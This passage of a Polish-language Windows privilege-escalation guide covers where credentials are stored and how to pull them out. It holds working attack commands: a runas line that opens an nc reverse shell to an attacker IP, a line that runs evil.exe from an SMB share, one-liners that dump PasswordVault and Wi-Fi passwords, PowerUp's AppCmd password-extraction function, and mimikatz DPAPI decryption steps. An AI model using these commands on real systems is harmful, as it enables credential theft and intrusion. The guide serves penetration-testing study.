Traktuj `DefaultUserName` i `DefaultDomainName` jako informacje o koncie, a nie dane uwierzytelniające. Niepusta wartość `DefaultPassword` lub `AltDefaultPassword` oznacza znalezione w rejestrze hasło w postaci jawnego tekstu. Jeśli występuje `AutoAdminLogon=1`, ale nie można odczytać hasła w postaci jawnego tekstu, jest to tylko wskazówka: [Sysinternals Autologon może przechowywać hasło jako sekret LSA](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), a zwykły odczyt rejestru nie pozwala ustalić, czy taki sekret istnieje ani czy można go pobrać. Przed zgłoszeniem ujawnienia danych uwierzytelniających sprawdź uprawnienia dostępu i faktyczną konfigurację logowania.

### <span class="translation-source-anchor" id="menedżer-poświadczeń--windows-vault"></span><span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>Menedżer poświadczeń / Magazyn Windows

Z [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
Magazyn Windows przechowuje dane uwierzytelniające użytkowników do serwerów, witryn internetowych i innych programów, których **Windows** może używać do **automatycznego logowania użytkowników**. Początkowo może się wydawać, że użytkownicy mogą zapisać dane uwierzytelniające do serwisów takich jak Facebook, Twitter czy Gmail, a przeglądarki będą logować ich automatycznie, ale tak to nie działa.

Magazyn Windows przechowuje dane uwierzytelniające, których Windows może używać do automatycznego logowania użytkowników. Oznacza to, że każda **aplikacja Windows, która potrzebuje danych uwierzytelniających, aby uzyskać dostęp do zasobu** (serwera lub witryny internetowej), **może korzystać z tego Menedżera poświadczeń** i Magazynu Windows oraz używać zapisanych danych uwierzytelniających, zamiast wymagać od użytkowników każdorazowego wpisywania nazwy użytkownika i hasła.

Jeśli aplikacje nie współpracują z Menedżerem poświadczeń, nie sądzę, by mogły używać danych uwierzytelniających do danego zasobu. Jeśli więc Twoja aplikacja chce korzystać z magazynu, powinna w jakiś sposób **komunikować się z Menedżerem poświadczeń i żądać danych uwierzytelniających do tego zasobu** z domyślnego magazynu.

Użyj `cmdkey`, aby wyświetlić dane uwierzytelniające zapisane na komputerze.

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

Następnie możesz użyć `runas` z opcjami `/savecred`, aby skorzystać z zapisanych poświadczeń. Poniższy przykład uruchamia zdalny plik wykonywalny z udziału SMB.

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

Korzystanie z `runas` przy użyciu podanego zestawu danych uwierzytelniających.

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

Zwróć uwagę na mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html) lub na dane z [modułu Empire Powershells](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1).

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP PasswordVault / Magazyn poświadczeń

Nowoczesne aplikacje UWP dla systemu Windows, Microsoft Edge i nowoczesne usługi systemowe przechowują tokeny uwierzytelniające oraz hasła w postaci zwykłego tekstu w magazynie Universal Windows Platform (UWP) `PasswordVault` (udostępnianym również jako `Web Credentials` w `vaultcmd`). Ten magazyn jest izolowany między sesjami, a jego zawartość można odszyfrować natywnie bez uprawnień administratora ani uprawnień `SeDebugPrivilege`.

Wykonaj to polecenie PowerShell w aktywnej sesji użytkownika, aby natychmiast uzyskać zrzut wszystkich przechowywanych nazw użytkowników i haseł w postaci zwykłego tekstu oraz je odszyfrować:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

**Data Protection API (DPAPI)** udostępnia metodę symetrycznego szyfrowania danych, wykorzystywaną przede wszystkim w systemie operacyjnym Windows do symetrycznego szyfrowania asymetrycznych kluczy prywatnych. Szyfrowanie to wykorzystuje sekret użytkownika lub systemu, aby znacząco zwiększyć entropię.

**DPAPI umożliwia szyfrowanie kluczy za pomocą klucza symetrycznego wyprowadzonego z danych uwierzytelniających użytkownika**. W przypadku szyfrowania systemowego wykorzystuje sekrety uwierzytelniające systemu w domenie.

Klucze RSA użytkownika zaszyfrowane za pomocą DPAPI są przechowywane w katalogu `%APPDATA%\Microsoft\Protect\{SID}`, gdzie `{SID}` oznacza [identyfikator zabezpieczeń](https://en.wikipedia.org/wiki/Security_Identifier) użytkownika. **Klucz DPAPI, przechowywany w tym samym pliku co klucz główny chroniący klucze prywatne użytkownika**, zwykle składa się z 64 bajtów losowych danych. (Należy pamiętać, że dostęp do tego katalogu jest ograniczony: polecenie `dir` w CMD nie pozwala wyświetlić jego zawartości, choć można ją wyświetlić za pomocą PowerShell).

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

Możesz użyć **modułu mimikatz** `dpapi::masterkey` z odpowiednimi argumentami (`/pvk` lub `/rpc`), aby je odszyfrować.

**Pliki z poświadczeniami chronione hasłem głównym** zwykle znajdują się w:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Możesz użyć **modułu mimikatz** `dpapi::cred` z odpowiednim `/masterkey` do odszyfrowania.\
Możesz **wyodrębnić wiele kluczy DPAPI** **masterkey** z **pamięci** za pomocą modułu `sekurlsa::dpapi` (jeśli masz uprawnienia roota).


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>Poświadczenia PowerShell

**Poświadczenia PowerShell** są często używane do **pisania skryptów** i automatyzacji, ponieważ umożliwiają wygodne przechowywanie zaszyfrowanych poświadczeń. Poświadczenia są chronione za pomocą **DPAPI**, co zwykle oznacza, że może je odszyfrować tylko ten sam użytkownik na tym samym komputerze, na którym zostały utworzone.

Wyeksportowane poświadczenie może mieć dowolną nazwę pliku lub `.xml` ścieżkę. Gdy skrypt lub spis plików wskazuje takie poświadczenie, ustal rzeczywisty katalog profilu konta, zamiast zakładać `C:\Users`: [System Windows może umieszczać profile w innych lokalizacjach](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). Plik, który można odczytać, jest jedynie wskazówką; [system Windows `Export-Clixml` wiąże zaszyfrowane poświadczenie z użytkownikiem, który je wyeksportował, oraz z komputerem](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml), a każde odzyskane konto musi mieć osobno odpowiednie uprawnienia do docelowej usługi. Najpierw sprawdź ścieżki i listy ACL, nie wyświetlając zaszyfrowanych ani jawnych wartości podczas rutynowego przeglądu.

Aby **odszyfrować** poświadczenia PS z pliku, który je zawiera, możesz:

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>Wi-Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>Zapisane połączenia RDP

Można je znaleźć w `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
oraz w `HKCU\Software\Microsoft\Terminal Server Client\Servers\`

### <span class="translation-source-anchor" id="ostatnio-uruchamiane-polecenia"></span><span class="translation-source-anchor" id="recently-run-commands"></span>Ostatnio uruchomione polecenia

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**Menedżer poświadczeń pulpitu zdalnego**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

Użyj modułu **Mimikatz** `dpapi::rdg` z odpowiednimi `/masterkey`, aby **odszyfrować dowolne pliki .rdg**\
Za pomocą modułu Mimikatz `sekurlsa::dpapi` możesz **wyodrębnić z pamięci wiele kluczy głównych DPAPI**

**mRemoteNG używa innego magazynu połączeń.** Sprawdź pliki XML, które można odczytać, w `%APPDATA%\mRemoteNG` oraz w folderze Dokumenty użytkownika, w tym pliki o zwyczajnych nazwach, takich jak `config.xml`. Zidentyfikuj strukturę danych połączeń i zaszyfrowane atrybuty `Password`, zanim uznasz plik XML za potencjalne źródło poświadczeń. Przechowywana wartość nie jest hasłem DPAPI/RDCMan; możliwość jej odzyskania zależy od ustawień szyfrowania pliku oraz od tego, czy użyto niestandardowego hasła głównego. Podczas szeroko zakrojonego przeszukiwania unikaj wypisywania zaszyfrowanych wartości.

**Wyeksportowane profile Remote Desktop Plus** mogą być również dostępne do odczytu w katalogach użytkowników lub we współdzielonym folderze administracyjnym. Starszy plik eksportu `profiles.xml` zawiera wpisy `Data/Profile` z elementami `ProfileName`, `Password` i `Secure`. Traktuj niepusty element hasła jako potencjalne źródło poświadczeń, nie wypisując go ani nie zakładając, że zawiera zwykły tekst: [producent wskazuje](https://www.donkz.nl/), że ochronę profilu można powiązać z kontem i komputerem, na których został utworzony, albo skonfigurować mniej restrykcyjnie. Zanim zaczniesz na nim polegać, potwierdź pochodzenie pliku i warunki odzyskania danych.

### Sticky Notes

Użytkownicy często korzystają z aplikacji StickyNotes na stacjach roboczych z systemem Windows, aby **zapisywać hasła** i inne informacje, nie zdając sobie sprawy, że jest to plik bazy danych. Plik ten znajduje się w `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` i zawsze warto go wyszukać oraz sprawdzić.

Użytkownicy czasem zapisują hasła i inne informacje w aplikacjach do tworzenia notatek. Aplikacja Sticky Notes firmy Microsoft jest zwykle dostarczana jako pakiet i często przechowuje notatki w `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`; starsze lub inne aplikacje mogą korzystać z pozostałych magazynów w profilu użytkownika, w tym z LevelDB. Zanim uznasz brak pliku SQLite za brak notatek, ustal, jaka aplikacja jest zainstalowana i jakiego formatu przechowywania używa.

Jeśli Sticky Notes używa dziennika zapisu z wyprzedzeniem SQLite, kopia samego `plum.sqlite` może nie zawierać ostatnio zatwierdzonych notatek. Zachowaj odpowiadający mu `plum.sqlite-wal` wraz ze spójną kopią bazy danych i dołącz `plum.sqlite-shm`, gdy jest dostępny; indeks pamięci współdzielonej można odbudować, ale WAL stanowi część trwałego stanu bazy danych. Zobacz [dokumentację SQLite dotyczącą WAL](https://www.sqlite.org/wal.html). Notatka zawierająca nazwę konta lub hasło jest jedynie potencjalnym źródłem poświadczeń: osobno zweryfikuj konto, dozwolony dostęp i ponowne użycie hasła. Zaszyfrowany rekord menedżera haseł wymaga ponadto rzeczywistego klucza deszyfrującego i interpretacji właściwej dla aplikacji, zanim będzie można na jego podstawie potwierdzić możliwość zalogowania się na konto o wyższych uprawnieniach.

### AppCmd.exe

**Pamiętaj, że aby odzyskać hasła za pomocą AppCmd.exe, musisz być administratorem i działać na wysokim poziomie integralności.**\
**AppCmd.exe** znajduje się w katalogu `%systemroot%\system32\inetsrv\`.\
Jeśli ten plik istnieje, możliwe, że skonfigurowano pewne **poświadczenia**, które można **odzyskać**.

Ten kod pochodzi z [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1):

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

Sprawdź, czy `C:\Windows\CCM\SCClient.exe` istnieje .\
Instalatory są **uruchamiane z uprawnieniami SYSTEM**, a wiele z nich jest podatnych na **DLL Sideloading (informacje z** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)**).**

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>Pliki i rejestr (dane uwierzytelniające)

### <span class="translation-source-anchor" id="artefakty-danych-uwierzytelniających-w-rejestrze-narzędzi-wsparcia"></span><span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>Artefakty danych uwierzytelniających w rejestrze narzędzi pomocy zdalnej

Niektóre starsze instalacje narzędzi pomocy zdalnej zachowują nazwy wartości związanych z hasłami pod stałymi kluczami rejestru aplikacji. Na przykład `SecurityPasswordAES` TeamViewer wskazywała skonfigurowane stałe hasło sesji w wersjach starszych niż 9, zgodnie z [wyjaśnieniem klucza rejestru opublikowanym przez producenta](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988). Nazwa wartości jest jedynie wskazówką do dalszej analizy: przed oceną tych danych uwierzytelniających sprawdź zainstalowaną wersję, możliwy do odczytania zapis wartości, jego format oraz aktualne działanie uwierzytelniania. Przejście od hasła do narzędzia pomocy zdalnej do konta Windows o wyższych uprawnieniach wymaga ponadto rzeczywistego ponownego użycia hasła oraz uprawnienia do korzystania z tego konta. Nie umieszczaj szyfrogramów ani odzyskanych haseł w wynikach rutynowego wyliczania zasobów.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>Udostępnione arkusze kalkulacyjne z chronionymi arkuszami

Jeśli podejrzewasz, że dostępny do odczytu współdzielony skoroszyt zawiera dane kont, rozróżnij **szyfrowanie pliku** od ochrony arkusza lub ukrycia kolumn. [Microsoft stwierdza](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel), że ochrona arkusza kontroluje możliwość edycji i nie jest zabezpieczeniem; sama w sobie nie oznacza, że zawartość skoroszytu jest zaszyfrowana. Przeglądaj wyłącznie istotne pliki, do których dostępu masz upoważnienie, i unikaj wypisywania potencjalnych sekretów podczas szeroko zakrojonego wyliczania zasobów. Dostępna do odczytu ścieżka `.xlsx`, chroniony arkusz ani ukryta kolumna same w sobie nie dowodzą, że istnieją dane uwierzytelniające lub że jakiekolwiek konto ma wyższe uprawnienia; osobno zweryfikuj rzeczywiste dane i aktualne uprawnienia kont.

### <span class="translation-source-anchor" id="zachowane-poprawki-zmian-na-serwerze-ci"></span><span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>Zachowane patche zmian na serwerze CI

Serwer CI może zachowywać przesłane zmiany w kodzie źródłowym w swoim katalogu danych nawet po zakończeniu buildu. [Dokumentacja TeamCity wskazuje](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html), że `system/changes` służy do przechowywania zmian pochodzących ze zdalnych uruchomień; katalog danych można skonfigurować i nie musi znajdować się pod `ProgramData`. Dostępny do odczytu patch może zachować usunięte lub dodane odwołania do pliku z danymi uwierzytelniającymi, klucza szyfrowania albo skryptu korzystającego z obu. Na przykład proces PowerShell wykorzystujący `ConvertTo-SecureString -Key` wymaga zarówno klucza AES, jak i zaszyfrowanego ciągu; [dokumentacja Microsoftu wskazuje](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring), że klucz jest dostarczany osobno. Najpierw przejrzyj tylko nazwy dostępnych patchy, a następnie, mając odpowiednie upoważnienie, sprawdź istotną zawartość bez wypisywania sekretów w wynikach rutynowego wyliczania zasobów. Sama ścieżka patcha, zaszyfrowana wartość lub odwołanie do klucza nie dowodzą, że dane uwierzytelniające są ważne ani że można uzyskać wyższe uprawnienia. Ogranicz dostęp do katalogu danych za pomocą list ACL i unikaj zatwierdzania sekretów w zmianach używanych do buildów.

### <span class="translation-source-anchor" id="własna-rotacja-hasła-lokalnego-administratora"></span><span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>Własny mechanizm rotacji hasła lokalnego administratora

Własny mechanizm rotacji haseł może przechowywać zaszyfrowane hasło lokalnego administratora w lokalnej usłudze, a jednocześnie trzymać dane uwierzytelniające do magazynu danych w dostępnym do odczytu pliku `.env` lub obok pliku wykonywalnego aktualizatora. Przeanalizuj łącznie zaplanowane zadanie aktualizatora, jego konto, listy ACL konfiguracji, nasłuchującą usługę oraz uprawnienia do magazynu danych. Magazyn danych dostępny tylko przez interfejs loopback nadal jest osiągalny dla użytkownika lokalnego, który ma ważne dane uwierzytelniające, ale samo uwierzytelnienie nie dowodzi uprawnienia do odczytu odpowiednich rekordów. Jeśli seed szyfrowania lub materiał klucza są dostępne obok szyfrogramu, przeanalizuj dokładny sposób wyprowadzania klucza, zanim uznasz to szyfrowanie za godne zaufania. Schemat, który deterministycznie wyprowadza klucz AES z ujawnionego seeda przy użyciu pakietu Go [`math/rand`](https://pkg.go.dev/math/rand), nie nadaje się do ochrony tego hasła; dokumentacja Go wskazuje, że pakiet ten jest nieodpowiedni do zastosowań wymagających bezpiecznej losowości. Zanim uznasz odzyskane hasło za drogę do eskalacji uprawnień, potwierdź, że jest aktualne i należy do konta będącego członkiem lokalnej grupy Administrators. Samo zaplanowane zadanie, ścieżka `.env` lub zaszyfrowany blok danych nie dowodzą spełnienia żadnego z tych warunków. Nie umieszczaj haseł ani materiału klucza w wynikach rutynowego wyliczania zasobów.

Do zarządzania hasłami lokalnych administratorów używaj [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview). Przechowywanie danych w katalogu lub w Entra oraz mechanizmy kontroli dostępu tego rozwiązania różnią się od tych w niestandardowym lokalnym magazynie danych; podobnie [role Elasticsearch](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) decydują o tym, czy uwierzytelniony użytkownik magazynu danych może odczytać określony indeks.

### <span class="translation-source-anchor" id="archiwa-wtyczek-serwera-java-i-ponowne-użycie-danych-uwierzytelniających"></span><span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Archiwa pluginów serwera Java i ponowne użycie danych uwierzytelniających

Niektóre pluginy serwerów Java są rozpowszechniane jako archiwa JAR w katalogu `plugins` serwera. Dostępny do odczytu niestandardowy plugin może zawierać konfigurację lub kod bajtowy z osadzonymi danymi uwierzytelniającymi do usługi. Przeglądaj archiwum tylko wtedy, gdy masz do tego upoważnienie, i nie umieszczaj odzyskanych sekretów w wynikach rutynowego wyliczania zasobów. Sama ścieżka pluginu nie dowodzi, że istnieje sekret, a odzyskane hasło do usługi prowadzi do wyższych uprawnień tylko wtedy, gdy jest również ważne dla konta o wyższych uprawnieniach. Sprawdź odpowiednie listy ACL plików i zastąp ponownie używane dane uwierzytelniające odrębnymi sekretami. Informacje o układzie katalogów znajdziesz w [przewodniku instalacji pluginów PaperMC](https://docs.papermc.io/paper/adding-plugins/), a o zawartości archiwów — w [dokumentacji JAR firmy Oracle](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html).

### <span class="translation-source-anchor" id="dane-uwierzytelniające-wbudowanej-bazy-danych-openfire"></span><span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Dane uwierzytelniające we wbudowanej bazie danych Openfire

Instalacja Openfire korzystająca z wbudowanej bazy danych może przechowywać `openfire.script` pod `Openfire\embedded-db`. Jeśli bieżące konto może je odczytać, przeanalizuj łącznie rekordy `OFUSER` i właściwość `passwordKey`. [Dokumentacja dostawcy użytkowników Openfire](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) podaje, że hasła mogą być przechowywane w postaci jawnej lub zaszyfrowane kluczem zapisanym w tej właściwości. Odzyskane hasło ma znaczenie dla eskalacji uprawnień tylko wtedy, gdy nadal jest ważne dla tożsamości o wyższych uprawnieniach; sama nazwa pliku nie dowodzi ani możliwości odczytu, ani ponownego użycia danych uwierzytelniających. Ścieżka jest wskazówką inwentaryzacyjną, dlatego nie umieszczaj zawartości bazy danych ani danych uwierzytelniających w wynikach rutynowego wyliczania zasobów.

Osobny plik `Openfire\conf\openfire.xml` może ujawnić skonfigurowane porty konsoli administracyjnej i interfejs, na którym nasłuchuje, nawet jeśli używana jest zewnętrzna baza danych. Openfire często wiąże konsolę administracyjną z interfejsem loopback; konto lokalne nadal może połączyć się z tym adresem, jeśli usługa nasłuchuje. Sprawdź łącznie faktycznie działającą usługę nasłuchującą, autoryzowaną rolę administratora, zasady przesyłania pluginów i tożsamość usługi Openfire. Administrator, który może zainstalować plugin, może spowodować wykonanie jego kodu w kontekście usługi, co może oznaczać bardzo wysokie uprawnienia, gdy usługa działa jako LocalSystem. Pasujące hasło do konta lub dostępna do odczytu ścieżka konfiguracji same w sobie nie dowodzą dostępu do konsoli administracyjnej ani możliwości wykonania kodu. Zobacz [przewodnik producenta dotyczący instalacji i zarządzania pluginami](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) oraz [właściwość API dotyczącą przesyłania pluginów](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html).

### <span class="translation-source-anchor" id="konfiguracja-serwera-zarządzania-kryminalistycznego"></span><span class="translation-source-anchor" id="forensic-management-server-configuration"></span>Konfiguracja serwera do analizy śledczej

Konfiguracje serwera Velociraptor, zwykle o nazwie `server.config.yaml`, mogą zawierać `CA.private_key` wewnętrznego urzędu certyfikacji. Jeśli użytkownik o niższych uprawnieniach może odczytać ten klucz, może być w stanie wystawić certyfikat klienta API. To, czy prowadzi to do wyższych uprawnień, zależy od ról użytkowników na serwerze, dostępności API oraz tożsamości, w ramach której działa serwer lub docelowy agent. Konfiguracja klienta zawiera inny materiał; znalezienie jej nie oznacza dostępu do urzędu certyfikacji serwera. Niektóre wdrożenia przechowują klucz prywatny urzędu certyfikacji offline, więc dostępna do odczytu konfiguracja serwera może również nie zawierać klucza podpisującego.

Na serwerze Windows sprawdź listę ACL konfiguracji **serwera** w jego katalogu instalacyjnym oraz wszelkich chronionych kopii zapasowych. Jedną z możliwych lokalizacji jest `%ProgramFiles%\VelociraptorServer\server.config.yaml`; jeśli usługa ma skonfigurowaną inną ścieżkę, użyj tej ścieżki. Potwierdź, że bieżąca tożsamość może odczytać plik i że `CA.private_key` rzeczywiście jest w nim obecny. Unikaj wypisywania klucza prywatnego w logach lub wynikach wyliczania zasobów. Procedura producenta `config api_client` wykorzystuje klucz urzędu certyfikacji do wystawienia certyfikatu klienta, ale potrzebna jest również skuteczna rola po stronie serwera; jej utworzenie lub zmiana mogą wymagać prawa zapisu do magazynu danych albo ponownego uruchomienia. Istniejąca tożsamość na serwerze z wysokimi uprawnieniami może stanowić drogę dostępu nawet wtedy, gdy taki zapis nie jest możliwy. Zapytania API z uprawnieniami do wykonywania kodu działają w odpowiednim kontekście serwera lub agenta, który może mieć bardzo wysokie uprawnienia.

Chroń konfigurację serwera i kopie zapasowe restrykcyjnymi listami ACL, w miarę możliwości przechowuj klucz podpisujący urzędu certyfikacji offline oraz ograniczaj role API i dostęp do usług nasłuchujących. Zobacz [dokumentację API Velociraptor](https://docs.velociraptor.app/docs/server_automation/server_api/) i [wytyczne dotyczące konfiguracji zabezpieczeń](https://docs.velociraptor.app/docs/deployment/security/).

### <span class="translation-source-anchor" id="putty-creds"></span>Dane uwierzytelniające Putty

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY to osobny menedżer sesji. Jego natywny, zaszyfrowany magazyn może znajdować się w `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat`, natomiast wyeksportowana kopia zapasowa sesji może nosić nazwę `sessions-backup.dat` i być przechowywana gdzie indziej. [Przewodnik SolarWinds dotyczący eksportu](https://thwack.solarwinds.com/discussion/comment/115591) podaje, że eksporty są szyfrowane hasłem i mogą zawierać sesje, klucze, skrypty, tagi i relacje; [forum pomocy technicznej](https://thwack.solarwinds.com/discussion/4520/saved-session-lost) wskazuje lokalizację natywnego magazynu. Najpierw sprawdź uprawnienia do plików i ścieżki. Znalezienie któregokolwiek z tych plików nie ujawnia jego hasła ani nie dowodzi, że jakiekolwiek zapisane dane uwierzytelniające nadal są ważne lub zapewniają wyższe uprawnienia.

### <span class="translation-source-anchor" id="klucze-hostów-ssh-putty"></span><span class="translation-source-anchor" id="putty-ssh-host-keys"></span>Klucze hostów SSH w PuTTY

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>Klucze SSH w rejestrze

Prywatne klucze SSH mogą być przechowywane w kluczu rejestru `HKCU\Software\OpenSSH\Agent\Keys`, więc warto sprawdzić, czy znajduje się tam coś interesującego:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

Jeśli znajdziesz jakikolwiek wpis w tej ścieżce, prawdopodobnie będzie to zapisany klucz SSH. Jest przechowywany w postaci zaszyfrowanej, ale można go łatwo odszyfrować za pomocą [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract).\
Więcej informacji o tej technice znajdziesz tutaj: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

Jeśli usługa `ssh-agent` nie jest uruchomiona i chcesz, aby uruchamiała się automatycznie podczas startu systemu, wykonaj:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> Wygląda na to, że ta technika nie jest już skuteczna. Próbowałem utworzyć klucze SSH, dodać je za pomocą `ssh-add` i zalogować się przez SSH na maszynę. Klucz rejestru HKCU\Software\OpenSSH\Agent\Keys nie istnieje, a procmon nie wykrył użycia `dpapi.dll` podczas uwierzytelniania kluczem asymetrycznym.

### <span class="translation-source-anchor" id="unattended-files"></span>Pliki instalacji nienadzorowanej

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

